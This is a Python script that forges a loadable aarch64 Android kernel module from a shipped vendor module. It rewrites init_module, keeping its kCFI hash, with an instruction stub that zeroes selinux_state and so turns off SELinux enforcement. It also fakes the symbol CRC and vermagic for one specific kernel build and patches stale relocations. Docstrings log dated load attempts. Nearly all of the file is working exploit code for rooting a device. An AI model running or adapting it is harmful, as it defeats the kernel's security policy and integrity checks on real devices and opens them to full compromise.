#!/usr/bin/env python3
"""Build a loadable aarch64 .ko without a kernel tree.

Strategy: transplant.  Take a shipped vendor module as the skeleton so that
everything the loader is fussy about -- the kCFI type hash in front of
init_module, the struct module layout, section ordering, the relocation
machinery -- is inherited rather than guessed.  Then:

  * overwrite init_module's body (still behind its original CFI hash) with a
    stub that stores zero at (char *)&_printk + DELTA,
  * append a _printk import: one symtab entry, one strtab string, one
    __versions record carrying the CRC this kernel expects, one ABS64
    relocation for the literal slot,
  * rewrite .modinfo with a fresh name and the vermagic the kernel reports,
  * drop the sections DFRoot's Makefile also strips.

The delta comes from the kernel image: selinux_state - _printk.
"""
import struct
import sys

KERNEL_VERMAGIC = ("5.15.144-android13-8-gc8ae98590581-ab151 "
                   "SMP preempt mod_unload modversions aarch64")
SELINUX_STATE_MINUS_PRINTK = 0x2B25EB8
PRINTK_CRC = 0x92997ED8
MODULE_NAME = "dfr0"

SHT_NULL, SHT_PROGBITS, SHT_SYMTAB, SHT_STRTAB, SHT_RELA = 0, 1, 2, 3, 4
SHF_ALLOC, SHF_WRITE, SHF_EXECINSTR = 1, 2, 4
STB_GLOBAL, STT_NOTYPE, STT_FUNC, STT_SECTION, STT_OBJECT = 1, 0, 2, 3, 1
R_AARCH64_ABS64 = 257


class Elf:
    def __init__(self, path):
        d = open(path, "rb").read()
        self.data = d
        shoff = struct.unpack_from("<Q", d, 0x28)[0]
        shentsize = struct.unpack_from("<H", d, 0x3A)[0]
        shnum = struct.unpack_from("<H", d, 0x3C)[0]
        shstrndx = struct.unpack_from("<H", d, 0x3E)[0]
        self.entry = struct.unpack_from("<Q", d, 0x18)[0]
        self.sections = []
        for i in range(shnum):
            o = shoff + i * shentsize
            name, typ, flags, addr, off, size, link, info, align, entsize = \
                struct.unpack_from("<IIQQQQIIQQ", d, o)
            self.sections.append(dict(name_off=name, type=typ, flags=flags,
                                      addr=addr, off=off, size=size, link=link,
                                      info=info, align=align, entsize=entsize,
                                      data=bytearray(d[off:off + size])))
        strtab = self.sections[shstrndx]["data"]
        for s in self.sections:
            end = strtab.index(b"\0", s["name_off"])
            s["name"] = strtab[s["name_off"]:end].decode("utf-8", "replace")

    def by_name(self, name):
        for i, s in enumerate(self.sections):
            if s["name"] == name:
                return i
        return None

    def symtab(self):
        i = self.by_name(".symtab")
        s = self.sections[i]
        strtab = self.sections[s["link"]]["data"]
        out = []
        for k in range(s["size"] // 24):
            o = k * 24
            nm, info, other, shndx, val, sz = struct.unpack_from("<IBBHQQ", s["data"], o)
            end = strtab.index(b"\0", nm)
            out.append(dict(name=strtab[nm:end].decode("utf-8", "replace"),
                            info=info, other=other, shndx=shndx, value=val, size=sz))
        return out


def build(src, dst):
    e = Elf(src)
    print(f"skeleton {src}: {len(e.sections)} sections, entry {e.entry:#x}")

    # ---- 1. locate init_module and its body -------------------------------
    syms = e.symtab()
    im = next(i for i, s in enumerate(syms) if s["name"] == "init_module")
    body_off = syms[im]["value"]
    body_len = syms[im]["size"]
    text = e.by_name(".text")
    print(f"init_module @ .text+{body_off:#x}, {body_len} bytes")

    # kCFI: the 4 bytes in front of a function are its type hash.  Replacing
    # the body only keeps it intact, so the indirect call from do_one_initcall
    # still passes.
    cfi = bytes(e.sections[text]["data"][body_off - 4:body_off])
    print(f"CFI type hash in front of it: {cfi.hex(' ')}")

    # aarch64 stub, 8 words, then the literal slot on an 8-byte boundary
    insns = [
        0x58000100,  # ldr  x0, <literal>      ; x0 = &_printk
        0xD28BD701,  # movz x1, #0x5eb8
        0xF2A05641,  # movk x1, #0x02b2, lsl #16   ; x1 = SELINUX_STATE_MINUS_PRINTK
        0x8B010000,  # add  x0, x0, x1         ; x0 = &selinux_state
        0x3900001F,  # strb wzr, [x0]          ; enforcing = 0
        0x2A1F03E0,  # mov  w0, wzr
        0xD65F03C0,  # ret
        0xD503201F,  # nop  (pad so the literal is 8-byte aligned)
    ]
    stub = b"".join(struct.pack("<I", i) for i in insns)
    lit_off = body_off + len(stub)
    assert len(stub) == 32 and lit_off % 8 == 0
    assert len(stub) + 8 <= body_len, "stub does not fit in init_module"
    e.sections[text]["data"][body_off:body_off + len(stub)] = stub
    e.sections[text]["data"][lit_off:lit_off + 8] = b"\0" * 8
    print(f"stub written at +{body_off:#x}, literal slot at +{lit_off:#x}")

    # snapshot: does an alternatives entry rewrite bytes we just took?
    alt = e.by_name(".altinstructions")
    if alt is not None and e.sections[alt]["size"] >= 13:
        a = e.sections[alt]["data"]
        insn_off = struct.unpack_from("<i", a, 0)[0]
        if body_off <= insn_off < body_off + len(stub):
            print(f"!! alternatives entry targets +{insn_off:#x}, inside our stub")
        else:
            print(f"alternatives entry targets +{insn_off:#x} (outside stub, fine)")

    # ---- 2. add the _printk import ---------------------------------------
    sym_index = len(syms)
    strtab_i = e.by_name(".strtab")
    strtab = e.sections[strtab_i]
    name_off = len(strtab["data"])
    strtab["data"] += b"_printk\0"
    strtab["size"] = len(strtab["data"])

    symtab_i = e.by_name(".symtab")
    st = e.sections[symtab_i]
    st["data"] += struct.pack("<IBBHQQ", name_off, (STB_GLOBAL << 4) | STT_NOTYPE,
                              0, 0, 0, 0)
    st["size"] = len(st["data"])

    vers_i = e.by_name("__versions")
    v = e.sections[vers_i]
    v["data"] += struct.pack("<Q", PRINTK_CRC) + b"_printk".ljust(56, b"\0")
    v["size"] = len(v["data"])
    print(f"_printk: sym #{sym_index}, __versions now {v['size'] // 64} entries")

    # ABS64 relocation for the literal slot, appended to the .rela that
    # already targets .text
    rela_i = None
    for i, s in enumerate(e.sections):
        if s["type"] == SHT_RELA and s["info"] == text:
            rela_i = i
            break
    assert rela_i is not None
    r = e.sections[rela_i]
    r["data"] += struct.pack("<QQq", lit_off, (sym_index << 32) | R_AARCH64_ABS64, 0)
    r["size"] = len(r["data"])
    print(f"added ABS64 reloc to {e.sections[rela_i]['name']}")

    # ---- 3. fresh .modinfo ------------------------------------------------
    mi = e.by_name(".modinfo")
    modinfo = b"\0".join([
        b"license=GPL",
        b"description=DFRoot-style selinux_state write",
        b"name=" + MODULE_NAME.encode(),
        b"vermagic=" + KERNEL_VERMAGIC.encode(),
        b"intree=Y",
    ]) + b"\0"
    e.sections[mi]["data"] = bytearray(modinfo)
    e.sections[mi]["size"] = len(modinfo)

    tm = e.by_name(".gnu.linkonce.this_module")
    tmd = e.sections[tm]["data"]
    old = tmd[0x18:0x18 + 56].split(b"\0")[0]
    tmd[0x18:0x18 + 56] = MODULE_NAME.encode().ljust(56, b"\0")
    print(f"__this_module name {old!r} -> {MODULE_NAME!r}")

    # ---- 4. drop what DFRoot's Makefile also strips ----------------------
    drop = {".BTF", ".BTF.base", ".llvm_addrsig", ".note.Linux",
            ".note.gnu.property", ".comment", ".note.GNU-stack"}
    kept, remap = [], {}
    for i, s in enumerate(e.sections):
        if i == 0 or s["name"] in drop:
            continue
        remap[i] = len(kept) + 1
        kept.append(s)
    print(f"dropped {len(e.sections) - 1 - len(kept)} sections, {len(kept)} kept")

    # fix shndx in symtab and sh_link/sh_info everywhere
    for s in kept:
        if s["type"] == SHT_SYMTAB:
            d = s["data"]
            for k in range(len(d) // 24):
                o = k * 24 + 6
                shndx = struct.unpack_from("<H", d, o)[0]
                if shndx:
                    struct.unpack_from("<H", d, o)
                    struct.pack_into("<H", d, o, remap.get(shndx, 0))
        if s["link"]:
            s["link"] = remap.get(s["link"], 0)
        if s["type"] == SHT_RELA:
            s["info"] = remap.get(s["info"], 0)

    # ---- 5. serialise -----------------------------------------------------
    out = bytearray(b"\0" * 64)
    for s in kept:
        if not s["size"]:
            s["off"] = len(out) if s["type"] != SHT_NULL else 0
            continue
        while len(out) % max(s["align"], 1):
            out.append(0)
        s["off"] = len(out)
        out += s["data"]

    shstrtab = bytearray(b"\0")
    for s in kept:
        s["name_off"] = len(shstrtab)
        shstrtab += s["name"].encode() + b"\0"
    while len(out) % 8:
        out.append(0)
    shstr_off = len(out)
    out += shstrtab
    shstr_idx = len(kept) + 1

    while len(out) % 8:
        out.append(0)
    shoff = len(out)
    out += b"\0" * 64                                   # section 0
    for s in kept:
        out += struct.pack("<IIQQQQIIQQ", s["name_off"], s["type"], s["flags"],
                           0, s["off"], s["size"], s["link"], s["info"],
                           s["align"], s["entsize"])
    out += struct.pack("<IIQQQQIIQQ", 0, SHT_STRTAB, 0, 0, shstr_off,
                       len(shstrtab), 0, 0, 1, 0)

    struct.pack_into("<4sBBBBB7x", out, 0, b"\x7fELF", 2, 1, 1, 0, 0)
    struct.pack_into("<HHIQQQIHHHHHH", out, 16,
                     1, 0x00B7, 1, 0, 0, shoff, 0, 64, 0, 0, 64,
                     len(kept) + 2, shstr_idx)

    open(dst, "wb").write(bytes(out))
    print(f"wrote {dst}: {len(out)} bytes, shoff {shoff:#x}, {len(kept) + 2} sections")



def postfix_orphan_symbols(path):
    """A symbol that pointed at a section we dropped ends up with st_shndx = 0,
    which the kernel reads as "undefined external" and tries to resolve --
    measured 2026-11-05 20:04 as eight "dfr0: Unknown symbol $d.22 / _note_8 /
    ..." lines and a load that never happened.

    With MODVERSIONS every real import has a __versions entry, so that set is
    the authoritative list of what may stay undefined.  Everything else with
    shndx 0 becomes SHN_ABS, which simplify_symbols() skips.  No renumbering is
    needed, so relocation symbol indices stay valid.
    """
    import struct as _s
    d = bytearray(open(path, "rb").read())
    shoff = _s.unpack_from("<Q", d, 0x28)[0]
    es, en, si = _s.unpack_from("<HHH", d, 0x3A)
    secs = [_s.unpack_from("<IIQQQQIIQQ", d, shoff + i * es) for i in range(en)]
    names = []
    for v in secs:
        e = d.index(b"\0", secs[si][4] + v[0])
        names.append(d[secs[si][4] + v[0]:e].decode())
    sym = next(v for v in secs if v[1] == 2)
    ver = secs[names.index("__versions")]
    imports = set()
    for i in range(ver[5] // 64):
        n = d[ver[4] + i * 64 + 8: ver[4] + i * 64 + 64].split(b"\0")[0]
        imports.add(bytes(n))
    strtab = secs[sym[6]][4]
    fixed = []
    for i in range(1, sym[5] // 24):
        off = sym[4] + i * 24
        n, info, other, shndx, val, sz = _s.unpack_from("<IBBHQQ", d, off)
        if shndx == 0:
            e = d.index(b"\0", strtab + n)
            if bytes(d[strtab + n:e]) not in imports:
                _s.pack_into("<H", d, off + 6, 0xFFF1)
                fixed.append(i)
    if fixed:
        open(path, "wb").write(bytes(d))
    print(f"postfix: {len(fixed)} orphan symbols -> SHN_ABS {fixed}")




def neutralise_stub_relocations(path, lo=0xE0, hi=0x108, keep_type=257):
    """The skeleton's init function is replaced by our 28-byte stub, but its
    relocations stay -- and the loader applies them to whatever bytes are now at
    those offsets.  Measured 2026-11-05 22:39: the stub's strb/mov/ret at
    0xf0/0xf4/0xf8 were rewritten into adrp/add/b, execution fell through the
    lost `ret` into the literal and the kernel took an "Oops - Undefined
    instruction" at init_module+0x20.

    R_AARCH64_NONE (type 0) is skipped by apply_relocate_add, so rewriting just
    the type keeps the section size and every offset intact.  keep_type is our
    own R_AARCH64_ABS64 for the literal.
    """
    import struct as _s
    d = bytearray(open(path, "rb").read())
    shoff = _s.unpack_from("<Q", d, 0x28)[0]
    es, en, si = _s.unpack_from("<HHH", d, 0x3A)
    secs = [_s.unpack_from("<IIQQQQIIQQ", d, shoff + i * es) for i in range(en)]
    killed = []
    for v in secs:
        if v[1] == 4 and v[7] == 3:          # SHT_RELA whose target is .text
            for k in range(v[5] // 24):
                o = v[4] + k * 24
                off, info, add = _s.unpack_from("<QQq", d, o)
                typ = info & 0xFFFFFFFF
                if lo <= off < hi and typ != keep_type:
                    _s.pack_into("<Q", d, o + 8, (info >> 32) << 32)
                    killed.append(hex(off))
    if killed:
        open(path, "wb").write(bytes(d))
    print(f"postfix: neutralised stub relocations {killed}")



if __name__ == "__main__":
    build(sys.argv[1], sys.argv[2])
    postfix_orphan_symbols(sys.argv[2])
    neutralise_stub_relocations(sys.argv[2])
